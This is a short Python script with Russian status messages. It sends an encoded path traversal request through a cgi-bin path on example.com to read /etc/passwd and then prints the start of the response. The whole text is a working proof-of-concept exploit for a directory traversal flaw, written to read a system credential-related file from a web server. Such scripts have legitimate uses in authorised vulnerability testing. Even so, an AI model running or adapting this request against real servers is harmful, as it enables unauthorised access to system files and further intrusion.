import requests

url = "http://example.com/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

print("[*] Отправка запроса с обходом пути...")

try:
    response = requests.get(url, timeout=5)

    if response.status_code == 200:
        print("[+] Потенциальная уязвимость обнаружена.")
        print("[+] Первые 200 символов ответа:")
        print(response.text[:200])
    else:
        print("[-] Уязвимость не подтверждена. Код ответа:", response.status_code)

except requests.exceptions.RequestException as e:
    print("[-] Ошибка соединения:", e)
